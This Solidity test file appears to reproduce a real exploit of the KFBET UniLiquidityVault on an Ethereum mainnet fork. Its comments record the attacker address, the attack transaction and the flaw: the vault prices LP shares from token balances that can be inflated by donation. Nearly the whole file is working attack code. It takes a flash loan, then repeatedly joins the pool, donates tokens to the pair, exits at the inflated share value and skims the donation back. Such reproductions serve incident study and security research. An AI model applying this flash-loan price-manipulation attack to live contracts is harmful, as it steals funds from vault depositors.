// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~125 USD (99% of the vault's WBTC/WETH LP)
// Attacker : https://etherscan.io/address/0xb10355eac0b27d98824c95a724c9f646dd16b8f9
// Vulnerable Contract : https://etherscan.io/address/0x18e9be45b0e917b5648eb6716ece2de87474e535 (KFBET, UniLiquidityVault)
// Attack Tx : https://etherscan.io/tx/0x5ad273e6ec44a145e2197fdf04cffa9695db0e9f9816be76beed688ccdb9e128
//
// @Analysis
// lpValue() values the vault's LP from token balances of the Uniswap pair, so tokens sent to the pair
// without a sync raise the share price. The attacker joins at the normal price, donates to the pair,
// exits against the inflated value, skims the donation back, then burns the rest of its shares.

interface IKfERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IKfVault {
    function joinPool(uint256) external;
    function exitPool(uint256) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function totalValue() external view returns (uint256);
    function lpValue() external view returns (uint256);
}

interface IKfPair {
    function skim(address) external;
    function mint(address) external returns (uint256);
}

interface IKfRouter {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
}

interface IKfBalancer {
    function flashLoan(address, address[] calldata, uint256[] calldata, bytes calldata) external;
}

contract KfbetVault_exp is BaseTestWithBalanceLog {
    address constant WBTC = 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    IKfVault constant VAULT = IKfVault(0x18e9BE45B0E917b5648Eb6716ECE2dE87474E535);
    IKfPair constant PAIR = IKfPair(0xBb2b8038a1640196FbE3e38816F3e67Cba72D940);
    IKfRouter constant ROUTER = IKfRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    IKfBalancer constant BALANCER = IKfBalancer(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

    function setUp() public {
        vm.createSelectFork("mainnet", 26_751_355);
        fundingToken = USDT;
        vm.label(address(VAULT), "KFBET");
    }

    function testExploit() public balanceLog {
        uint256 usdtBefore = IKfERC20(USDT).balanceOf(address(this));
        address[] memory tokens = new address[](3);
        (tokens[0], tokens[1], tokens[2]) = (WBTC, WETH, USDT);
        uint256[] memory amounts = new uint256[](3);
        (amounts[0], amounts[1], amounts[2]) = (1_056_638_345, 1_201_930_094_629_555_933_930, 5000e6);
        BALANCER.flashLoan(address(this), tokens, amounts, "");
        // The attack tx kept 110.901362 USDT; earlier swaps in its block had moved the pair slightly.
        assertApproxEqRel(IKfERC20(USDT).balanceOf(address(this)) - usdtBefore, 110_901_362, 0.001e18);
    }

    function receiveFlashLoan(address[] calldata tokens, uint256[] calldata amounts, uint256[] calldata, bytes calldata) external {
        _approve(USDT, address(VAULT));
        _approve(USDT, address(ROUTER));
        address[] memory path = new address[](2);
        (path[0], path[1]) = (USDT, WETH);
        ROUTER.swapExactTokensForTokens(1e6, 0, path, address(this), block.timestamp);
        path = new address[](3);
        (path[0], path[1], path[2]) = (USDT, WETH, WBTC);
        ROUTER.swapExactTokensForTokens(1e6, 0, path, address(this), block.timestamp);

        for (uint256 i = 0; i < 14; i++) {
            // Nine tenths of the shares.
            VAULT.joinPool(9 * VAULT.lpValue());
            // Donation: the pair's balances rise, its reserves do not.
            _transfer(WETH, address(PAIR), amounts[1]);
            _transfer(WBTC, address(PAIR), amounts[0]);
            // As many shares as the vault's USDT covers at the inflated value.
            VAULT.exitPool(IKfERC20(USDT).balanceOf(address(VAULT)) * VAULT.totalSupply() / VAULT.totalValue());
            PAIR.skim(address(this));
            // 1 wei of WBTC and a little WETH, minted as LP before the last shares are redeemed.
            _transfer(WBTC, address(PAIR), 1);
            _transfer(WETH, address(PAIR), 10_000_000);
            PAIR.mint(address(this));
            VAULT.exitPool(VAULT.balanceOf(address(this)));
        }
        for (uint256 i = 0; i < tokens.length; i++) _transfer(tokens[i], address(BALANCER), amounts[i]);
    }

    function _transfer(address token, address to, uint256 amount) internal {
        (bool ok,) = token.call(abi.encodeCall(IKfERC20.transfer, (to, amount)));
        require(ok, "transfer");
    }

    function _approve(address token, address spender) internal {
        (bool ok,) = token.call(abi.encodeWithSignature("approve(address,uint256)", spender, type(uint256).max));
        require(ok, "approve");
    }
}
